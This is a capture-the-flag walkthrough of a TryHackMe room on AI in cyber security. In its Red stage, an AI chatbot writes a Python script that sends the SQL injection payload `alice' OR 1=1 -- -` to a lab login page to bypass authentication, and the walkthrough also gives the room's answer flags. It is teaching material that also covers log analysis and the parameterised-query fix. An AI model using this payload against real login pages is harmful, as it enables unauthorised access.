# AI in Security - old sAInt nick

![41 AI in Security - old sAInt nick](../assets/AIforcyber-aoc2025-y9wWQ1zRgB.jpg)

- **Room:** https://tryhackme.com/room/AIforcyber-aoc2025-y9wWQ1zRgB
- **Difficulty:** Easy (Beginner)
- **Type:** Advent of Cyber 2025 Day 4 — guided AI security showcase with the Van SolveIT chatbot on a deployed machine (AttackBox + target VM)
- **Creator:** Not stated on the room page
- **Official description:** "Unleash the power of AI by exploring it's uses within cyber security."

## Learning objectives

- How AI can be used as an assistant in cyber security for a variety of roles, domains and tasks
- Using an AI assistant to solve various tasks within cyber security
- Some of the considerations, particularly in cyber security, surrounding the use of AI

## Tools used

TryHackMe AttackBox or your own machine over OpenVPN, a web browser to reach the Van SolveIT chatbot at `http://MACHINE_IP`, and a terminal — `nano` and `python3` (with the `requests` library) — to save and run the AI-generated exploit script against the vulnerable web app on `MACHINE_IP:5000`

## Diagrams

### The room at a glance — theory, then a three-stage AI showcase

```mermaid
flowchart TD
    A[Start target VM + AttackBox\n~2 min boot] --> B[Task 1: Introduction\nTBFC trials Van SolveIT]
    B --> C[Task 2: Theory\nAI in cyber security]
    C --> D[Defensive: telemetry,\nalerts, auto-response]
    C --> E[Offensive: recon,\nscanner output, exploits]
    C --> F[Software: SAST/DAST\ncode scanning]
    C --> G[Considerations:\nverify output, data privacy,\nmodel security]
    D & E & F & G --> H[Practical: Van SolveIT\nat http://MACHINE_IP]
    H --> I[Red stage\nAI writes SQLi exploit]
    I --> J[Blue stage\nAI analyses attack logs]
    J --> K[Software stage\nAI audits source code]
    K --> L[Showcase complete\nflag THM{AI_MANIA}]
```

*Diagram: the room is theory first, then one guided practical — three AI showcases in a row, each unlocking the next, ending in the showcase flag. Diagram created for this writeup.*

### The red-team loop — AI writes the exploit, you run it and verify it

```mermaid
flowchart LR
    subgraph AI["Van SolveIT (Red stage)"]
        ASK[Ask for an exploit\nfor the login page]
        GEN[Generates Python\nrequests script]
    end
    subgraph You["Your AttackBox"]
        EDIT[Paste into script.py\nset target IP:5000]
        RUN[python3 script.py]
        OUT[Response reveals\nTHM{SQLI_EXPLOIT}]
    end
    subgraph Verify["Human check"]
        V[Read the script first\npayload: alice' OR 1=1 -- -]
        C[Confirm the bypass\nin the response body]
    end
    ASK --> GEN
    GEN --> EDIT
    EDIT --> RUN
    RUN --> OUT
    V --> EDIT
    C --> OUT
```

*Diagram: the AI does the tedious part (writing the exploit), but the room's own lesson is that you still read the script and verify the result before trusting it. Diagram created for this writeup.*

## Methodology

Start the target machine and the AttackBox (or connect your own machine over the TryHackMe VPN). The target takes about two minutes to boot. Van SolveIT, the AI assistant, lives on the target machine — open it in a browser at `http://MACHINE_IP` from the AttackBox or your VPN-connected machine. If the chatbot gets confused at any point, press the **Restart Chat** button at the top right; stages unlock as you progress, and you can revisit any unlocked stage by clicking its name at the top left. Chatbot replies can take a minute or two to appear.

### 1. Introduction — TBFC trials a new AI assistant

The Best Festival Company (TBFC) has been chasing AI excellence for two years, but Van Chatty, their in-house chatbot, wasn't meeting their standards. Now, with Christmas approaching, they are trialling a brand-new cyber security AI assistant, **Van SolveIT**, able to help the elves with defensive, offensive, and software tasks — to identify, confirm, and resolve vulnerabilities before the nay-sayers can.

**Answer — Task 1 (Introduction) has one checkbox prompt, "I have successfully started the AttackBox and the target machine!": no answer needed.**

### 2. AI in cyber security — why AI, and where it fits

AI is increasingly used in cyber security because it handles tedious, time-consuming work at speed, letting humans do the real magic. The room lists three capabilities and their security relevance:

| Feature of AI | Cyber security relevance |
|---|---|
| Processing large amounts of data | Analysing vast data from multiple types of sources — for example, system and network logs together |
| Behaviour analysis | Tracking normal behaviour and activities over a period of time and flagging anything out of the ordinary |
| Generative AI | Summarising or providing context behind a series of events |

**Answer — this section has no graded question; it is teaching material.**

### 3. Defensive security — AI on the blue team

AI agents speed up detection, investigation, and response: they continuously process telemetry (logs, network flows, endpoint signals), add context to alerts, and appear in vendor appliances such as AI-assisted firewalling and intrusion detection. Beyond detection, AI can automate responses — isolating an infected device, blocking a suspicious email, or flagging an unusual login attempt, all in real time.

**Answer — this section has no graded question; it is teaching material.**

### 4. Offensive security — AI on the red team

AI automates the labourious, time-consuming parts of a penetration test: reconnaissance and information gathering, analysing noisy scanner outputs, and mapping attack surfaces — so the pentester can spend more time on the tasks that need a human touch.

**Answer — this section has no graded question; it is teaching material.**

### 5. Software — AI as a code auditor

AI-driven software development sounds frightening — and the room agrees it partly is: "vibe coding" introduces vulnerabilities, and AI agents are great at identifying vulnerabilities but not quite as effective at writing secure code. Their real value in software is as a virtual colleague to bounce ideas off, and as SAST/DAST scanners that audit and analyse written code and applications for potential vulnerabilities.

**Answer — this section has no graded question; it is teaching material.**

### 6. Considerations of AI in cyber security — the catch

AI is not a silver bullet, and the room is explicit about the pitfalls:

- **Offensive use can break things:** you do not want to explain to a client that their services and websites are down because an AI caused a race condition or overwhelmed their systems.
- **Verify the output:** you cannot assume AI output is 100% correct — efforts must be made to verify the information it provides.
- **Data, fairness, reliability:** think carefully about the data AI learns from, how transparent and fair its decisions are, and how reliable it remains when the unexpected occurs.
- **Privacy and security:** keeping data private, securing AI models, and informing users properly all need careful management — and you do not own the output from AI.

**Answer — this section has no graded question; it is teaching material.**

### 7. Practical — the Van SolveIT showcase, Red stage (exploit generation)

Open Van SolveIT at `http://MACHINE_IP` and work through the three showcases in order: **Red** (generate and use an exploit script), **Blue** (analyse web logs of an attack), **Software** (analyse source code for vulnerabilities). The Red stage is the hands-on one: ask the AI agent to generate an exploit for the vulnerable login page (`login.php`), and it produces a Python script using a classic SQL injection payload to bypass authentication.

Save the AI-generated script to a file, updating the target IP to your machine's IP on port 5000:

```bash
nano script.py
```

```python
import requests

# Set up the login credentials
username = "alice' OR 1=1 -- -"
password = "test"

# URL to the vulnerable login page
url = "http://MACHINE_IP:5000/login.php"

# Set up the payload (the input)
payload = {
    "username": username,
    "password": password
}

# Send a POST request to the login page with our payload
response = requests.post(url, data=payload)

# Print the response content
print("Response Status Code:", response.status_code)
print("\nResponse Headers:")
for header, value in response.headers.items():
    print(f"  {header}: {value}")
print("\nResponse Body:")
print(response.text)
```

Save with `Ctrl + O`, exit with `Ctrl + X`, then run it:

```bash
python3 script.py
```

The payload `alice' OR 1=1 -- -` turns the login query's `WHERE` clause true for every row (and comments out the rest of the query), so the app logs you in without a valid password — and the response body contains a flag.

**Answer — flag: `THM{SQLI_EXPLOIT}`**

### 8. Practical — Blue stage (log analysis) and Software stage (code audit)

In the **Blue** stage, ask Van SolveIT to analyse the web server logs from the attack you just ran: it parses the logs, highlights the malicious entry, and identifies the attacker IP, the timestamp, and the SQLi signature (`1=1` in the username field) confirming the authentication bypass — summarising the event, reconstructing the timeline, and recommending remediation. In the **Software** stage, feed the vulnerable source code back to the AI: it points out the flawed line and suggests the fix — input sanitisation or parameterised queries, so user input is never treated as executable code by the database — with severity ratings, line-by-line locations, and exploitation scenarios.

**Answer — neither the Blue nor the Software stage has its own graded question; completing them unlocks the showcase flag below.**

### 9. Completing the showcase — the final flag

Once you have progressed through all three stages (Red, Blue, Software), Van SolveIT presents the flag for the showcase.

**Answer — flag: `THM{AI_MANIA}`**

### 10. Enjoyed today's room? — further reading

The room closes by recommending TryHackMe's **Defending Adverserial Attacks** room (the room's own spelling), where you learn how to harden and secure AI models.

**Answer — no graded answer; a recommendation, not a question.**

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | I have successfully started the AttackBox and the target machine! | No answer needed — checkbox task |
| 2 | Complete the AI showcase by progressing through all of the stages. What is the flag presented to you? | `THM{AI_MANIA}` |
| 3 | Execute the exploit provided by the red team agent against the vulnerable web application hosted at `MACHINE_IP:5000`. What flag is provided in the script's output after it? | `THM{SQLI_EXPLOIT}` |
| 4 | If you enjoyed today's room, feel free to check out the Defending Adverserial Attacks room, where you will learn how to harden and secure AI models. | No answer needed — recommendation, not a question |

Note: the room page itself does not state its difficulty or creator — "Easy" comes from the walkthroughs (the Medium walkthrough lists Easy, 30 minutes), and the question list above follows the room's own "Answer the questions below" sections as reproduced in the CrackingStation walkthrough. Both flags are confirmed in text by three independent walkthroughs (CrackingStation, cipherssecurity, and motasem-notes); the Medium walkthrough corroborates the three-stage methodology but shows the flags only in screenshots, not in text. One naming quirk: one walkthrough writes the assistant's name as "Van Solit" — the room's own text calls it "Van SolveIT", which is used throughout this writeup. The vulnerable app's IP in the cipherssecurity walkthrough (`10.48.178.173:5000`) is that author's own machine IP — use your own `MACHINE_IP` instead. The recommendation question spells the follow-up room "Defending Adverserial Attacks", which is the room's own spelling, preserved here.

## Key takeaways

- AI's real value in security is speed on tedious work: processing huge volumes of logs, establishing behavioural baselines, and summarising events — the human still does the judgement.
- On the blue team, AI turns raw telemetry into triage: it parses logs, highlights the malicious entry (here, the `1=1` SQLi signature), and can automate responses like isolating a device or blocking a login.
- On the red team, AI writes the exploit — but the workflow is still ask, generate, read, run, verify: the SQLi script is only useful once you have checked the payload (`alice' OR 1=1 -- -`) and confirmed the bypass in the response.
- In software security, AI is better at finding vulnerabilities (SAST/DAST scanning, code audit) than at writing secure code — the room calls that irony out explicitly.
- The room's central warning applies to its own exercise: never trust AI output blindly. Verify the script before running it, verify the finding before acting on it, and remember that automated exploitation can cause race conditions or take a client's systems down.
- The same three AI capabilities recur in every domain — mass data processing, behaviour analysis, generative summarisation — so one assistant (Van SolveIT) can plausibly cover red, blue, and software work.

## Sources

- Official room: https://tryhackme.com/room/AIforcyber-aoc2025-y9wWQ1zRgB
